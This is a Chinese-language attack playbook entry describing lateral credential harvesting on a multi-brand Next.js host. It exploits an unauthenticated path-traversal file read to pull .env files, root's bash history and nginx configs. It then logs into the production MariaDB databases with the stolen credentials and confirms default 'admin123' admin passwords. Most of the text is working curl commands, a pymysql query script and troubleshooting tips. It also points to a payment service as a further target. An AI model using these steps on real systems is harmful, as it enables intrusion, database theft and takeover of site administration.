# 同宿主多品牌 Next.js 前端 .env 横向收割 → 各自独立生产 MariaDB 凭据

## 0. 与已有条目的关系

- 入口原语（未认证 `GET /api/upload/..%2f…` 任意文件读、Node 以 root 运行、5 级 `../` 跳到 `/`）
  见 kb **1104** `digidice-api-upload-filename-traversal-env-db-leak`。
- 本条目的**增量**：同一台 Web 节点的 `/var/www/html` 下并存多个白标品牌，
  **每个品牌目录有自己的 `.env` / `.env.local`**；不止入口品牌能拖库，兄弟品牌的
  **独立生产库凭据同样可读，且这些库监听公网 3306、口令可直接认证登录**。
- 纠偏：1104 §5.3 记录过「直连节点 `.env` 1057B/1297B 未见 DATABASE_URL」——那只针对**入口品牌目录**。
  本条实测兄弟品牌目录的 `.env` 明确带 `DATABASE_URL`，不要因为一次 grep 为空就放弃横向。

## 1. 前置条件

1. 存在未认证路径穿越文件读（本环境：`/api/upload/[filename]`，`/` 必须编码成 `%2f`）。
2. 进程以 root 运行，5 级 `../` 可跳到 `/`（深度不同就 5~8 逐级试）。
3. 执行机能出网访问 DB 主机的 3306（本环境为托管商共享 DB 主机，`user@%` 全来源可连）。
4. 本机如设了系统代理，curl 必须 `--noproxy '*'`；Python 用直连会话（不要继承代理）。

## 2. 步骤

### 2.1 证明原语并定位 cwd

```bash
B=http://<WEB_IP>:3001
# 阳性对照：确定存在的文件
curl --noproxy '*' -sS "$B/api/upload/..%2fpackage.json" | head -c 120
# 自证 root 与部署路径
curl --noproxy '*' -sS "$B/api/upload/..%2f..%2f..%2f..%2f..%2fproc%2fself%2fenviron" \
  | tr '\0' '\n' | grep -E 'USER=|pm_cwd|PM2_HOME'
```

若 `USER=root`、`pm_cwd=/var/www/html/<app>` → 后面按 5 级 `../` 读宿主机文件。

### 2.2 枚举同机其他品牌目录

```bash
P='..%2f..%2f..%2f..%2f..%2f'; V='var%2fwww%2fhtml'

# a) nginx vhost → 全部品牌目录与端口映射
curl --noproxy '*' -sS "$B/api/upload/${P}etc%2fnginx%2fsites-available%2f"
# b) 运维历史 → pm2 应用名/部署目录
curl --noproxy '*' -sS "$B/api/upload/${P}root%2f.bash_history" | grep -iE 'pm2|/var/www'
# c) 直接按品牌名猜（CDN 首页、证书、搜索引擎、兄弟域名后缀都是线索）
#    判据：200 且正文是一行行 KEY=VALUE
curl --noproxy '*' -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$B/api/upload/${P}${V}%2f<brand>%2f.env"
```

同一套模板的多品牌站通常每个品牌一个目录 + 一个端口（`:3001/:3003/:3005…`），代码同构、配置独立。

### 2.3 逐品牌读 `.env` 与 `.env.local`

```bash
for d in <brandA> <brandB> <brandC>; do
  for f in .env .env.local; do
    curl --noproxy '*' -sS -o "/tmp/$d.$f" \
      -w "$d/$f %{http_code} %{size_download}\n" \
      "$B/api/upload/${P}${V}%2f${d}%2f${f}"
  done
done
# 关键字段
grep -H 'DATABASE_URL\|SITE_NAME\|API_KEY' /tmp/<brand>* 
```

实测现象：入口品牌 `.env` 可能只有 `NEXT_PUBLIC_*`（对外 API 地址/密钥），
而兄弟品牌目录的 `.env` 是几十行完整配置，含 `SITE_NAME` 与 `DATABASE_URL`。
第三个品牌可能只在 `.env.local` 里放第三方 key、没有 `DATABASE_URL` ——
**所以两个文件都要读，且不要用「某品牌没库凭据」推断其他品牌也没有**。

### 2.4 解析 `DATABASE_URL`

```bash
grep -h '^DATABASE_URL' /tmp/<brand>.* | sed -E 's#(://[^:]+:)[^@]+@#\1<REDACTED>@#'
# 形态：mysql://<db_user>:<password>@<db_host>:3306/<db_name>
```

本环境特征：同一托管商、同一固定用户前缀 + 品牌后缀，
`db_user` 与 `db_name` 相同（如 `uXXXXX_<brand>`），库名写错会报 `Unknown database`。

### 2.5 直连生产库验证（只读）

凭据走环境变量，不要落盘到脚本或报告：

```bash
export DBH=<db_host> DBPORT=3306 DBU=<db_user> DBP='<REDACTED>' DBN=<db_name>
python3 - <<'PY'
import os, pymysql
c = pymysql.connect(host=os.environ['DBH'], port=int(os.environ.get('DBPORT',3306)),
                    user=os.environ['DBU'], password=os.environ['DBP'],
                    database=os.environ['DBN'], connect_timeout=8)
cur = c.cursor()
for q in ("select version(), current_user()", "show tables",
          "show grants", "select username,password,role from User"):
    cur.execute(q); print(q, '->', cur.fetchall())
PY
```

判据：

| 回显 | 结论 |
|---|---|
| 连接成功 + `11.8.9-MariaDB-log` + `current_user()=<user>@%` | 凭据有效，且来源不受限（`@%`） |
| `Post / SeoPage / Tag / User / _PostToTag` | 同模板 CMS 库，非资金库 |
| `User` 仅 `admin/SUPER_ADMIN` 且 bcrypt 校验 `admin123` 为真 | 后台默认口令未改 |
| `FATAL: Access denied for user` | 口令错 / 来源 IP 受限；不是漏洞不成立 |
| timeout / `Lost connection` | 3306 被防火墙或白名单阻断 |
| `Unknown database` | 库名解析错（多租户同前缀易串库） |

### 2.6 后台口令验证

```python
import bcrypt
bcrypt.checkpw(b"admin123", stored_hash.encode())   # 实测 True
```

## 3. 常见失败原因

- **404**：品牌目录名猜错。以 nginx vhost、`pm2 dump.pm2`、`~/.bash_history` 里的真实目录名为准。
- **只读 `.env` 就下结论**：有的品牌库地址在 `.env.local`，两个都要读。
- **200 但是整页 HTML**：被 rewrite 到前端 SPA，不是穿越；用 `package.json` 做阳性对照。
- **层数不对**：cwd 深度不同，5~8 级逐级试；`../` 里的 `/` 必须是 `%2f`。
- **多租户串库**：同一 DB 主机上 `user` 与 `db` 同前缀不同后缀，凭据要成对使用。
- **把 CMS 库当资金库**：这些 MySQL 只有内容/SEO/用户表；出款链路在同机 px 微服务 + PostgreSQL，
  需要另走相应条目。

## 4. 价值边界与后续

- 一次穿越可横到多个品牌：每个品牌一套独立库 + 一个 `SUPER_ADMIN`（默认 `admin123`）
  → 可进各品牌 CMS 后台（发内容/改 SEO/建号）。
- 资金面：不在此库。先 `SHOW GRANTS` 确认权限，验证写能力用只读查询 / 事务内 `SELECT ... FOR UPDATE` 回滚，
  **不要改余额或直接建号**。
- 所有口令、token、私钥一律脱敏为 `<REDACTED>` 后再写报告。
